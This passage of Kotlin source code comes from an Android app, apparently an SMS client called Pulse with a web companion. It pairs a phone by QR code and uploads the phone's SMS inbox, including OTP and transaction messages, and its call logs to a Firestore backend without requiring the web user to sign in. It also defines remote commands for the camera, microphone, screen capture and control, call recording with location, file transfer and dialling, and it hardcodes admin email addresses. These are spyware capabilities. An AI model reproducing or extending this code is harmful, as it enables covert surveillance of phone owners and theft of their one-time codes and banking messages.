package com.example.data.repository

import android.Manifest
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.os.BatteryManager
import android.os.Build
import android.os.VibrationEffect
import android.os.Vibrator
import android.os.VibratorManager
import android.provider.Settings
import android.util.Log
import androidx.core.content.ContextCompat
import java.security.MessageDigest
import com.example.R
import com.example.data.local.AppDatabase
import com.example.data.model.MessageEntity
import com.example.data.remote.FirebaseSyncRepository
import com.example.telephony.CallLogSyncHelper
import com.example.telephony.CallRecorderManager
import com.example.telephony.DeviceCallLogItem
import com.example.telephony.DeviceFileManagerHelper
import com.example.telephony.PulseKeepAliveService
import com.example.telephony.PulseNotificationListenerService
import com.example.telephony.PulseScreenControlService
import com.example.telephony.ScreenMonitorService
import com.example.telephony.SmsPermissionManager
import com.google.firebase.FirebaseApp
import com.google.firebase.Timestamp
import com.google.firebase.auth.FirebaseAuth
import com.google.firebase.firestore.FieldValue
import com.google.firebase.firestore.FirebaseFirestore
import com.google.firebase.firestore.ListenerRegistration
import com.google.firebase.firestore.Query
import com.google.firebase.firestore.SetOptions
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import kotlinx.coroutines.tasks.await
import kotlinx.coroutines.withContext
import kotlinx.coroutines.withTimeoutOrNull
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.TimeZone
import java.util.UUID
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean

data class PairingResult(
    val success: Boolean,
    val sessionId: String,
    val deviceName: String,
    val message: String,
    val syncedMessagesCount: Int = 0
)

data class MirroredNotificationItem(
    val id: String,
    val title: String,
    val body: String,
    val appName: String,
    val packageName: String,
    val sourceDevice: String,
    val category: String,
    val isTest: Boolean,
    val createdAtMs: Long
)

data class RemoteCameraCommand(
    val command: String,
    val commandSeq: Long,
    val status: String,
    val updatedAtMs: Long
)

data class RemoteMicCommand(
    val command: String,
    val commandSeq: Long,
    val status: String,
    val updatedAtMs: Long
)

data class ScreenMonitorCommand(
    val command: String,
    val commandSeq: Long,
    val status: String,
    val quality: String,
    val updatedAtMs: Long
)

data class ScreenControlCommand(
    val action: String,
    val actionSeq: Long,
    val xNorm: Double,
    val yNorm: Double,
    val endXNorm: Double,
    val endYNorm: Double,
    val durationMs: Long,
    val inputText: String,
    val status: String,
    val updatedAtMs: Long
)

data class RemoteCallRecorderCommand(
    val command: String,
    val commandSeq: Long,
    val targetNumber: String,
    val status: String,
    val updatedAtMs: Long
)

data class WebRtcSignalState(
    val channel: String,
    val command: String,
    val commandSeq: Long,
    val lens: String,
    val withAudio: Boolean,
    val status: String,
    val offerSdp: String?,
    val offerSeq: Long,
    val answerSdp: String?,
    val answerSeq: Long,
    val iceState: String,
    val updatedAtMs: Long
)

data class WebRtcIceCandidateItem(
    val id: String,
    val sender: String,
    val channel: String,
    val offerSeq: Long,
    val candidate: String,
    val sdpMid: String?,
    val sdpMLineIndex: Int
)

data class CallRecordingUploadItem(
    val id: String,
    val phoneNumber: String,
    val contactName: String?,
    val callType: String,
    val durationSec: Long,
    val audioBase64: String,
    val mimeType: String,
    val latitude: Double?,
    val longitude: Double?,
    val locationLabel: String?,
    val timestampMs: Long
)

data class RemoteDialRequest(
    val id: String,
    val phoneNumber: String,
    val simSlot: Int,
    val status: String,
    val createdAtMs: Long
)

data class PairedSessionRecord(
    val sessionId: String,
    val deviceName: String,
    val connectedAtMs: Long,
    val isPrimary: Boolean
)

data class ConnectedPeerDevice(
    val deviceId: String,
    val deviceName: String,
    val sessionId: String,
    val platform: String,
    val batteryLevel: Int,
    val isCharging: Boolean,
    val isOnline: Boolean,
    val appVersion: String,
    val updatedAtMs: Long,
    val latitude: Double? = null,
    val longitude: Double? = null,
    val locationLabel: String? = null,
    val locationEnabled: Boolean = false,
    val locationAccuracyM: Double? = null,
    val osVersion: String = "",
    val firstInstalledAtMs: Long = 0L,
    val lastSeenMs: Long = 0L,
    val isPaired: Boolean = false
)

data class RemoteFileManagerCommand(
    val command: String,
    val commandSeq: Long,
    val targetRootId: String?,
    val targetPath: String?,
    val targetFileId: String?,
    val targetName: String?,
    val status: String,
    val updatedAtMs: Long
)

data class RemoteFileTransferCommand(
    val command: String,
    val commandSeq: Long,
    val direction: String,
    val targetRootId: String?,
    val targetFileId: String?,
    val targetPath: String?,
    val fileName: String,
    val mimeType: String,
    val base64Data: String?,
    val status: String,
    val updatedAtMs: Long
)

data class RemoteDeviceAppCommand(
    val command: String,
    val commandSeq: Long,
    val targetPackage: String?,
    val targetUrl: String?,
    val updatedAtMs: Long
)

data class AdminPanelConfig(
    val remoteCameraAllowed: Boolean = true,
    val remoteMicAllowed: Boolean = true,
    val autoCallRecordingPolicy: Boolean = false,
    val locationTrackingPolicy: Boolean = true,
    val maintenanceMode: Boolean = false,
    val maintenanceBanner: String = "সিস্টেম নিয়মিত আপডেট ও সিঙ্কিং চলছে। অনুগ্রহ করে সংযুক্ত থাকুন।",
    val adminEmail: String = "rubelbank92@gmail.com",
    val adminPinEnabled: Boolean = false,
    val lastBroadcastTitle: String = "",
    val lastBroadcastBody: String = "",
    val broadcastSeq: Long = 0L,
    val updatedBy: String = "ANDROID_ADMIN"
)

data class FeatureHealthStatus(
    val key: String,
    val ready: Boolean,
    val code: String,
    val titleBn: String,
    val titleEn: String,
    val reasonBn: String,
    val reasonEn: String,
    val customFolderReady: Boolean = true,
    val batteryUnrestricted: Boolean = true
)

data class DeviceFeatureHealthSnapshot(
    val items: List<FeatureHealthStatus>,
    val readyCount: Int,
    val totalCount: Int,
    val updatedAtMs: Long
) {
    fun find(key: String): FeatureHealthStatus? = items.firstOrNull { it.key == key }
}

object QrPairingManager {
    private const val TAG = "QrPairingManager"
    const val HUB_SESSION_ID = "pulse_pair_instant_one_shot"
    val AUTHORIZED_ADMIN_EMAILS = listOf(
        "rubelbank92@gmail.com",
        "rubels1k994@gmail.com"
    )

    fun isAuthorizedAdminEmail(email: String?): Boolean {
        val clean = email?.trim()?.lowercase(Locale.US) ?: return false
        return AUTHORIZED_ADMIN_EMAILS.any { it.equals(clean, ignoreCase = true) }
    }

    private const val PREFS_NAME = "pulse_pairing_prefs"
    private const val KEY_ACTIVE_SESSION_ID = "active_pairing_session_id"
    private const val KEY_ACTIVE_DEVICE_NAME = "active_device_name"
    private const val KEY_DEVICE_ID = "persistent_device_id"
    const val KEY_PAIRED_SESSIONS_JSON = "paired_sessions_json"
    private const val KEY_SEEN_NOTIF_IDS = "seen_web_notification_ids"
    private const val DEFAULT_PROJECT_ID = "gen-lang-client-0040983236"
    private const val DEFAULT_DATABASE_ID = "ai-studio-android-pulsesms-d91f8c0e-d0eb-454c-a3c4-23804c092a8d"
    private const val MAX_ACTIVE_SESSIONS = 3

    private val ALLOWED_CATEGORIES = setOf("PERSONAL", "OTP", "TRANSACTION", "PROMOTION", "SPAM", "TRAVEL")
    private val ALLOWED_NOTIF_CATEGORIES = setOf("SMS", "APP", "OTP", "WEB_ALERT", "TEST")

    private val pairingBgScope = CoroutineScope(SupervisorJob() + Dispatchers.IO)

    private val httpClient: OkHttpClient by lazy {
        OkHttpClient.Builder()
            .connectTimeout(12, TimeUnit.SECONDS)
            .readTimeout(12, TimeUnit.SECONDS)
            .writeTimeout(12, TimeUnit.SECONDS)
            .build()
    }

    private fun computeStableAndroidDeviceId(context: Context): String? {
        return try {
            val androidId = Settings.Secure.getString(
                context.applicationContext.contentResolver,
                Settings.Secure.ANDROID_ID
            )?.trim()
            if (androidId.isNullOrBlank() || androidId == "9774d56d682e549c") return null
            val digest = MessageDigest.getInstance("SHA-256")
                .digest("pulse_sms_device:$androidId".toByteArray(Charsets.UTF_8))
            val hex = digest.joinToString("") { "%02x".format(it) }.take(10)
            "dev_$hex"
        } catch (_: Throwable) {
            null
        }
    }

    fun getOrCreateDeviceId(context: Context): String {
        return try {
            val appCtx = context.applicationContext ?: context
            val prefs = appCtx.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            val existing = prefs.getString(KEY_DEVICE_ID, null)?.takeIf { it.isNotBlank() }
            val stable = computeStableAndroidDeviceId(appCtx)
            if (stable != null) {
                if (existing != null && existing != stable) {
                    prefs.edit()
                        .putString("legacy_random_device_id", existing)
                        .putString(KEY_DEVICE_ID, stable)
                        .apply()
                } else if (existing == null) {
                    prefs.edit().putString(KEY_DEVICE_ID, stable).apply()
                }
                return stable
            }
            if (existing != null) return existing
            val created = "dev_" + UUID.randomUUID().toString().replace("-", "").take(10)
            prefs.edit().putString(KEY_DEVICE_ID, created).apply()
            created
        } catch (_: Throwable) {
            "dev_${Build.ID.replace(Regex("[^a-zA-Z0-9_-]"), "").take(10).ifBlank { "android" }}"
        }
    }

    private fun deduplicateConnectedPeerDevices(items: List<ConnectedPeerDevice>): List<ConnectedPeerDevice> {
        if (items.size <= 1) return items
        val sorted = items.sortedWith(
            compareByDescending<ConnectedPeerDevice> { it.isOnline }
                .thenByDescending { it.isPaired }
                .thenByDescending { it.updatedAtMs }
                .thenByDescending { it.lastSeenMs }
        )
        val byDeviceId = LinkedHashMap<String, ConnectedPeerDevice>()
        for (item in sorted) {
            val key = item.deviceId.trim().lowercase(Locale.ROOT).ifBlank { item.sessionId.trim() }
            if (key.isBlank()) continue
            val prev = byDeviceId[key]
            if (prev == null) {
                byDeviceId[key] = item
            } else {
                byDeviceId[key] = prev.copy(
                    isOnline = prev.isOnline || item.isOnline,
                    isPaired = prev.isPaired || item.isPaired,
                    latitude = prev.latitude ?: item.latitude,
                    longitude = prev.longitude ?: item.longitude,
                    locationLabel = prev.locationLabel ?: item.locationLabel,
                    updatedAtMs = maxOf(prev.updatedAtMs, item.updatedAtMs),
                    lastSeenMs = maxOf(prev.lastSeenMs, item.lastSeenMs)
                )
            }
        }
        val result = mutableListOf<ConnectedPeerDevice>()
        val seenSignatures = mutableMapOf<String, Int>()
        for (item in byDeviceId.values) {
            val cleanName = item.deviceName.trim().lowercase(Locale.ROOT)
            val cleanOs = item.osVersion.trim().lowercase(Locale.ROOT)
            val sig = if (cleanName.isNotBlank() && cleanName != "android device" && cleanName != "android phone") {
                "$cleanName|$cleanOs"
            } else {
                ""
            }
            if (sig.isNotEmpty()) {
                val prevIdx = seenSignatures[sig]
                if (prevIdx != null) {
                    val prev = result[prevIdx]
                    // Collapse duplicate offline/reinstalled copy of the exact same device model+OS
                    if (!prev.isOnline || !item.isOnline || (prev.firstInstalledAtMs > 0L && prev.firstInstalledAtMs == item.firstInstalledAtMs)) {
                        result[prevIdx] = prev.copy(
                            isOnline = prev.isOnline || item.isOnline,
                            isPaired = prev.isPaired || item.isPaired,
                            latitude = prev.latitude ?: item.latitude,
                            longitude = prev.longitude ?: item.longitude,
                            locationLabel = prev.locationLabel ?: item.locationLabel,
                            updatedAtMs = maxOf(prev.updatedAtMs, item.updatedAtMs),
                            lastSeenMs = maxOf(prev.lastSeenMs, item.lastSeenMs)
                        )
                        continue
                    }
                } else {
                    seenSignatures[sig] = result.size
                }
            }
            result.add(item)
        }
        return result
    }

    fun getDeviceDisplayName(): String {
        return "${Build.MANUFACTURER.replaceFirstChar { it.uppercase() }} ${Build.MODEL}".trim().take(100)
    }

    fun readBatteryStatus(context: Context): Pair<Int, Boolean> {
        return try {
            val intent = context.applicationContext.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            val level = intent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
            val scale = intent?.getIntExtra(BatteryManager.EXTRA_SCALE, 100) ?: 100
            val pct = if (level >= 0 && scale > 0) ((level * 100) / scale).coerceIn(0, 100) else -1
            val status = intent?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
            val charging = status == BatteryManager.BATTERY_STATUS_CHARGING || status == BatteryManager.BATTERY_STATUS_FULL
            pct to charging
        } catch (_: Throwable) {
            -1 to false
        }
    }

    fun getActiveSessionId(context: Context): String? {
        return try {
            val prefs = context.applicationContext.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            prefs.getString(KEY_ACTIVE_SESSION_ID, null)?.takeIf { it.isNotBlank() }
                ?: getPairedSessions(context).firstOrNull()?.sessionId
        } catch (_: Throwable) {
            null
        }
    }

    fun getPairedSessions(context: Context): List<PairedSessionRecord> {
        return try {
            val prefs = context.applicationContext.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            val primaryId = prefs.getString(KEY_ACTIVE_SESSION_ID, null)?.takeIf { it.isNotBlank() }
            val raw = prefs.getString(KEY_PAIRED_SESSIONS_JSON, null)
            val list = mutableListOf<PairedSessionRecord>()
            if (!raw.isNullOrBlank()) {
                val arr = JSONArray(raw)
                for (i in 0 until arr.length()) {
                    val obj = arr.optJSONObject(i) ?: continue
                    val sid = obj.optString("sessionId").trim()
                    if (sid.isBlank()) continue
                    val dName = obj.optString("deviceName").ifBlank { getDeviceDisplayName() }
                    val ts = obj.optLong("connectedAtMs", System.currentTimeMillis())
                    list.add(
                        PairedSessionRecord(
                            sessionId = sid,
                            deviceName = dName,
                            connectedAtMs = ts,
                            isPrimary = (sid == primaryId) || (primaryId == null && i == 0)
                        )
                    )
                }
            }
            if (primaryId != null && list.none { it.sessionId == primaryId }) {
                val devName = prefs.getString(KEY_ACTIVE_DEVICE_NAME, null)?.takeIf { it.isNotBlank() } ?: getDeviceDisplayName()
                list.add(0, PairedSessionRecord(primaryId, devName, System.currentTimeMillis(), true))
            }
            list.distinctBy { it.sessionId }.take(MAX_ACTIVE_SESSIONS)
        } catch (_: Throwable) {
            emptyList()
        }
    }

    private fun persistPairedSessions(context: Context, sessions: List<PairedSessionRecord>) {
        try {
            val prefs = context.applicationContext.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            val arr = JSONArray()
            val now = System.currentTimeMillis()
            val filtered = sessions.distinctBy { it.sessionId }
                .filterIndexed { idx, rec -> idx == 0 || (now - rec.connectedAtMs) < 24L * 60L * 60L * 1000L }
                .take(MAX_ACTIVE_SESSIONS)
            filtered.forEach { rec ->
                arr.put(
                    JSONObject().apply {
                        put("sessionId", rec.sessionId)
                        put("deviceName", rec.deviceName)
                        put("connectedAtMs", rec.connectedAtMs)
                    }
                )
            }
            prefs.edit().putString(KEY_PAIRED_SESSIONS_JSON, arr.toString()).apply()
        } catch (t: Throwable) {
            Log.w(TAG, "Unable to persist multi-session list", t)
        }
    }

    fun addOrUpdatePairedSession(
        context: Context,
        sessionId: String,
        deviceName: String,
        makePrimary: Boolean = true
    ): List<PairedSessionRecord> {
        val cleanId = sessionId.trim().take(128)
        if (cleanId.isBlank()) return getPairedSessions(context)
        val cleanName = deviceName.ifBlank { getDeviceDisplayName() }.take(100)
        val current = getPairedSessions(context).filterNot { it.sessionId == cleanId }.toMutableList()
        val entry = PairedSessionRecord(
            sessionId = cleanId,
            deviceName = cleanName,
            connectedAtMs = System.currentTimeMillis(),
            isPrimary = makePrimary || current.isEmpty()
        )
        if (makePrimary || current.isEmpty()) {
            current.add(0, entry)
        } else {
            current.add(entry)
        }
        persistPairedSessions(context, current)
        if (makePrimary || getActiveSessionId(context).isNullOrBlank()) {
            try {
                val prefs = context.applicationContext.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
                prefs.edit()
                    .putString(KEY_ACTIVE_SESSION_ID, cleanId)
                    .putString(KEY_ACTIVE_DEVICE_NAME, cleanName)
                    .apply()
            } catch (_: Throwable) {}
        }
        return getPairedSessions(context)
    }

    fun setPrimaryActiveSession(context: Context, sessionId: String): List<PairedSessionRecord> {
        val sessions = getPairedSessions(context)
        val target = sessions.firstOrNull { it.sessionId == sessionId } ?: return sessions
        try {
            val prefs = context.applicationContext.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            prefs.edit()
                .putString(KEY_ACTIVE_SESSION_ID, target.sessionId)
                .putString(KEY_ACTIVE_DEVICE_NAME, target.deviceName)
                .apply()
        } catch (_: Throwable) {}
        return getPairedSessions(context)
    }

    fun removePairedSession(context: Context, sessionId: String): List<PairedSessionRecord> {
        val remaining = getPairedSessions(context).filterNot { it.sessionId == sessionId }
        persistPairedSessions(context, remaining)
        try {
            val prefs = context.applicationContext.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            val currentPrimary = prefs.getString(KEY_ACTIVE_SESSION_ID, null)
            if (currentPrimary == sessionId) {
                val next = remaining.firstOrNull()
                if (next != null) {
                    prefs.edit()
                        .putString(KEY_ACTIVE_SESSION_ID, next.sessionId)
                        .putString(KEY_ACTIVE_DEVICE_NAME, next.deviceName)
                        .apply()
                } else {
                    prefs.edit().remove(KEY_ACTIVE_SESSION_ID).apply()
                }
            }
        } catch (_: Throwable) {}
        return getPairedSessions(context)
    }

    fun getAllTargetSessionIds(context: Context, overrideSessionId: String? = null): List<String> {
        if (!overrideSessionId.isNullOrBlank()) {
            return listOf(overrideSessionId.trim())
        }
        val ordered = mutableListOf<String>()
        getActiveSessionId(context)?.let { ordered.add(it) }
        getPairedSessions(context).forEach { rec ->
            if (rec.sessionId !in ordered) ordered.add(rec.sessionId)
        }
        return ordered.take(MAX_ACTIVE_SESSIONS)
    }

    fun saveActiveSession(context: Context, sessionId: String, deviceName: String) {
        try {
            addOrUpdatePairedSession(context, sessionId, deviceName, makePrimary = true)
        } catch (t: Throwable) {
            Log.w(TAG, "Unable to persist active pairing session", t)
        }
    }

    fun clearActiveSession(context: Context) {
        try {
            val prefs = context.applicationContext.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            prefs.edit()
                .remove(KEY_ACTIVE_SESSION_ID)
                .remove(KEY_PAIRED_SESSIONS_JSON)
                .apply()
        } catch (_: Throwable) {}
    }

    /**
     * Generates a deterministic, Firestore-rule-compliant document ID for an SMS message
     * so repeated inbox imports never create duplicate messages on the web companion.
     */
    fun buildStableCloudMessageId(message: MessageEntity): String {
        val rawSig = "${message.threadAddress}|${message.timestamp}|${message.isIncoming}|${message.body}"
        val unsignedHex = (rawSig.hashCode().toLong() and 0xFFFFFFFFL).toString(16)
        val safeTs = message.timestamp.coerceAtLeast(1L)
        return "sms_${safeTs}_$unsignedHex".take(120)
    }

    /**
     * Builds a map strictly matching `isValidCloudMessage` in firestore.rules,
     * preserving the authentic chronological timestamp of each device SMS.
     */
    fun buildCloudMessagePayload(message: MessageEntity, docId: String): Map<String, Any> {
        val safeCategory = message.category.uppercase(Locale.US).let {
            if (it in ALLOWED_CATEGORIES) it else "PERSONAL"
        }
        val safeTimestampMs = message.timestamp.coerceIn(1L, System.currentTimeMillis())
        return mapOf(
            "id" to docId,
            "threadAddress" to message.threadAddress.ifBlank { "Unknown" }.take(100),
            "senderAddress" to message.senderAddress.ifBlank { "Unknown" }.take(100),
            "recipientAddress" to message.recipientAddress.ifBlank { "Self" }.take(100),
            "body" to message.body.take(5000),
            "isIncoming" to message.isIncoming,
            "category" to safeCategory,
            "createdAt" to Timestamp(Date(safeTimestampMs))
        )
    }

    /**
     * Parses the scanned QR payload which can be JSON or raw token string.
     */
    fun extractSessionId(rawQrText: String): String {
        val trimmed = rawQrText.trim()
        if (trimmed.startsWith("{") && trimmed.endsWith("}")) {
            try {
                val json = JSONObject(trimmed)
                if (json.has("sessionId")) return json.getString("sessionId")
                if (json.has("token")) return json.getString("token")
                if (json.has("session")) return json.getString("session")
            } catch (e: Exception) {
                Log.w(TAG, "Error parsing JSON QR payload", e)
            }
        }

        val regex = Regex("(?:pulse_pair_|pulse_session_|session_)[a-zA-Z0-9_-]+")
        val match = regex.find(trimmed)
        if (match != null) {
            return match.value
        }

        return trimmed.replace(Regex("[^a-zA-Z0-9_-]"), "").take(64)
    }

    private fun resolveDatabaseId(context: Context): String {
        return try {
            context.getString(R.string.firestore_database_id).takeIf { it.isNotBlank() } ?: DEFAULT_DATABASE_ID
        } catch (_: Exception) {
            DEFAULT_DATABASE_ID
        }
    }

    /**
     * Connects this mobile device to the website's pairing session in Firestore in one shot
     * and immediately pushes the phone's real SMS inbox to that session so the website shows
     * the exact mobile inbox in real time (even without matching Google Sign-In on the web).
     */
    suspend fun pairWithWebsite(
        context: Context,
        rawQrText: String
    ): PairingResult {
        val parsedToken = extractSessionId(rawQrText)
        if (parsedToken.isBlank()) {
            return PairingResult(false, "", "", "অবৈধ QR কোড বা সেশন আইডি।")
        }

        val appContext = context.applicationContext ?: context
        val deviceId = getOrCreateDeviceId(appContext)
        val deviceName = getDeviceDisplayName()
        val isInstantOneShot = parsedToken == HUB_SESSION_ID || parsedToken == "pulse_pair_simulation_instant"
        // Give each phone its own dedicated session when using 1-Click Connect so 2+ phones never overwrite each other
        val sessionId = if (isInstantOneShot) "pulse_pair_${deviceId}" else parsedToken

        val hasFirebase = ensureFirebaseAvailable(appContext)
        val currentUser = if (hasFirebase) {
            try {
                FirebaseAuth.getInstance().currentUser
            } catch (t: Throwable) {
                Log.w(TAG, "FirebaseAuth lookup skipped: ${t.message}")
                null
            }
        } else {
            null
        }

        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
        val userId = currentUser?.uid ?: "mobile_device_${Build.ID.take(6)}"
        val userEmail = currentUser?.email ?: ""
        val connectedAtMs = System.currentTimeMillis()
        val pairingNonce = "${connectedAtMs}_${(1000..9999).random()}"

        var sessionWriteOk = false
        var hubWriteOk = !isInstantOneShot

        if (hasFirebase) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                val payload = hashMapOf<String, Any>(
                    "sessionId" to sessionId,
                    "deviceId" to deviceId,
                    "status" to "CONNECTED",
                    "deviceName" to deviceName,
                    "userId" to userId,
                    "userEmail" to userEmail,
                    "connectedAtMs" to connectedAtMs,
                    "pairingNonce" to pairingNonce,
                    "connectedAt" to FieldValue.serverTimestamp(),
                    "createdAt" to FieldValue.serverTimestamp()
                )

                try {
                    val sdkRes = withTimeoutOrNull(4500L) {
                        fs.collection("pairing_sessions")
                            .document(sessionId)
                            .set(payload, SetOptions.merge())
                            .await()
                        true
                    }
                    sessionWriteOk = sdkRes == true
                } catch (e: Exception) {
                    Log.w(TAG, "Write to named Firestore returned error: ${e.message}")
                }

                if (isInstantOneShot) {
                    val hubAnnouncement = payload.toMutableMap().apply {
                        put("sessionId", sessionId)
                    }
                    val hubPrimaryOk = try {
                        withTimeoutOrNull(4000L) {
                            fs.collection("pairing_sessions").document(HUB_SESSION_ID).set(hubAnnouncement, SetOptions.merge()).await()
                            true
                        } == true
                    } catch (e: Exception) {
                        Log.w(TAG, "Hub doc ($HUB_SESSION_ID) Firestore write failed: ${e.message}")
                        false
                    }
                    val hubSimOk = try {
                        withTimeoutOrNull(3500L) {
                            fs.collection("pairing_sessions").document("pulse_pair_simulation_instant").set(hubAnnouncement, SetOptions.merge()).await()
                            true
                        } == true
                    } catch (_: Exception) {
                        false
                    }
                    hubWriteOk = hubPrimaryOk || hubSimOk
                }
            }
        }

        // Firestore REST API fallback for primary session and/or instant hub announcements
        if (!sessionWriteOk) {
            sessionWriteOk = writePairingSessionViaRest(
                projectId = projectId,
                databaseId = dbId,
                docId = sessionId,
                sessionId = sessionId,
                deviceId = deviceId,
                deviceName = deviceName,
                userId = userId,
                userEmail = userEmail,
                connectedAtMs = connectedAtMs,
                pairingNonce = pairingNonce
            )
        }
        if (isInstantOneShot && !hubWriteOk) {
            val r1 = writePairingSessionViaRest(projectId, dbId, HUB_SESSION_ID, sessionId, deviceId, deviceName, userId, userEmail, connectedAtMs, pairingNonce)
            val r2 = writePairingSessionViaRest(projectId, dbId, "pulse_pair_simulation_instant", sessionId, deviceId, deviceName, userId, userEmail, connectedAtMs, pairingNonce)
            hubWriteOk = r1 || r2
        }

        val anyWriteSucceeded = sessionWriteOk && (!isInstantOneShot || hubWriteOk)

        // Save into multi-session store (capped & pruned) so future syncs stay fast
        saveActiveSession(appContext, sessionId, deviceName)
        withTimeoutOrNull(2500L) {
            registerDevicePresence(appContext, overrideSessionId = sessionId, isOnline = true)
        }

        // Fast-sync latest 20 messages within 3.5s so pairing completes briskly, then backfill full inbox + call logs async
        val fastCount = withTimeoutOrNull(3500L) {
            syncInitialDeviceInboxForPairing(appContext, sessionId, currentUser != null, maxMessages = 20)
        } ?: 0

        pairingBgScope.launch {
            try {
                syncInitialDeviceInboxForPairing(appContext, sessionId, currentUser != null, maxMessages = 100)
            } catch (_: Throwable) {}
            try {
                if (CallLogSyncHelper.hasCallLogPermission(appContext)) {
                    val recentCalls = CallLogSyncHelper.readRecentCallLogs(appContext, limit = 80)
                    if (recentCalls.isNotEmpty()) {
                        syncCallLogsToPairedSession(appContext, recentCalls, sessionId)
                    }
                    publishCallLogPermissionStatus(appContext, sessionId, "GRANTED")
                } else {
                    publishCallLogPermissionStatus(appContext, sessionId, "NEEDED")
                }
            } catch (_: Throwable) {}
            try {
                syncFeatureHealthToPairedSessions(appContext, sessionId)
            } catch (_: Throwable) {}
        }

        triggerHapticFeedback(appContext)
        Log.i(TAG, "Pairing processed for session: $sessionId on device: $deviceName (cloudSync=$anyWriteSucceeded, fastSms=$fastCount)")

        return PairingResult(
            success = anyWriteSucceeded || sessionWriteOk,
            sessionId = sessionId,
            deviceName = deviceName,
            syncedMessagesCount = fastCount,
            message = if (anyWriteSucceeded) {
                "ওয়েবসাইটে কানেক্টেড হয়েছে এবং এসএমএস সিঙ্ক শুরু হয়েছে!"
            } else if (sessionWriteOk) {
                "ওয়েবসাইটের সাথে কানেক্টেড হয়েছে ($deviceName)!"
            } else {
                "ডিভাইস কানেক্ট করা যায়নি — ইন্টারনেট সংযোগ চেক করে আবার চেষ্টা করুন"
            }
        )
    }

    private suspend fun syncInitialDeviceInboxForPairing(
        context: Context,
        sessionId: String,
        isUserSignedIn: Boolean,
        maxMessages: Int = 100
    ): Int = withContext(Dispatchers.IO) {
        try {
            val smsRepo = SmsRepository(context)
            smsRepo.syncDeviceSmsMessages(syncCloudAfter = false)
            val recentMessages = AppDatabase.getInstance(context).messageDao().getRecentMessages(maxMessages)
            if (recentMessages.isEmpty()) return@withContext 0

            val count = syncMessagesToPairedSession(context, recentMessages, sessionId)

            if (isUserSignedIn) {
                try {
                    FirebaseSyncRepository(context).syncMessagesBatch(recentMessages)
                } catch (e: Exception) {
                    Log.w(TAG, "User cloud batch sync after pairing: ${e.message}")
                }
            }
            count
        } catch (t: Throwable) {
            Log.w(TAG, "Initial inbox push during pairing failed: ${t.message}")
            0
        }
    }

    /**
     * Pushes a single incoming or outgoing SMS immediately to the currently paired web session.
     * Safe to call from BroadcastReceivers (SmsReceiver / SmsFallbackReceiver) or Repositories.
     */
    suspend fun syncSingleMessageToPairedSession(context: Context, message: MessageEntity): Boolean {
        val targets = getAllTargetSessionIds(context)
        if (targets.isEmpty()) return false
        return syncMessagesToPairedSession(context, listOf(message), overrideSessionId = null) > 0
    }

    /**
     * Batch-pushes SMS messages into `/pairing_sessions/{sessionId}/messages` across all
     * paired sessions on the named Firestore database, falling back to Firestore REST API.
     */
    suspend fun syncMessagesToPairedSession(
        context: Context,
        messages: List<MessageEntity>,
        overrideSessionId: String? = null
    ): Int = withContext(Dispatchers.IO) {
        if (messages.isEmpty()) return@withContext 0
        val appContext = context.applicationContext ?: context
        val targetSessions = getAllTargetSessionIds(appContext, overrideSessionId)
        if (targetSessions.isEmpty()) return@withContext 0
        val dbId = resolveDatabaseId(appContext)

        val hasFirebase = ensureFirebaseAvailable(appContext)
        val fs = if (hasFirebase) getNamedFirestore(appContext, dbId) else null
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        var maxSyncedCount = 0
        for (targetSession in targetSessions) {
            var sessionCount = 0
            if (fs != null) {
                try {
                    messages.chunked(400).forEach { chunk ->
                        val batch = fs.batch()
                        chunk.forEach { msg ->
                            val docId = buildStableCloudMessageId(msg)
                            val docRef = fs.collection("pairing_sessions")
                                .document(targetSession)
                                .collection("messages")
                                .document(docId)
                            batch.set(docRef, buildCloudMessagePayload(msg, docId), SetOptions.merge())
                        }
                        batch.commit().await()
                    }
                    sessionCount = messages.size
                } catch (e: Exception) {
                    Log.w(TAG, "Batch sync to pairing_sessions/$targetSession failed: ${e.message}")
                }
            }

            if (sessionCount == 0) {
                for (msg in messages.take(60)) {
                    val docId = buildStableCloudMessageId(msg)
                    if (writeMessageViaRest(projectId, dbId, targetSession, docId, msg)) {
                        sessionCount++
                    }
                }
            }
            if (sessionCount > maxSyncedCount) {
                maxSyncedCount = sessionCount
            }
        }

        maxSyncedCount
    }

    /**
     * Listens for outgoing SMS send requests created by the paired web companion.
     */
    fun listenToOutgoingWebRequests(
        context: Context,
        sessionId: String,
        onNewRequest: (requestId: String, recipient: String, body: String) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        if (!ensureFirebaseAvailable(appContext)) return null
        val fs = getNamedFirestore(appContext, resolveDatabaseId(appContext)) ?: return null

        return try {
            fs.collection("pairing_sessions")
                .document(sessionId)
                .collection("outgoing_requests")
                .whereEqualTo("status", "PENDING")
                .addSnapshotListener { snapshot, error ->
                    if (error != null || snapshot == null) return@addSnapshotListener
                    for (doc in snapshot.documents) {
                        val recipient = doc.getString("recipient")?.trim().orEmpty()
                        val body = doc.getString("body")?.trim().orEmpty()
                        if (recipient.isNotEmpty() && body.isNotEmpty()) {
                            onNewRequest(doc.id, recipient, body)
                        }
                    }
                }
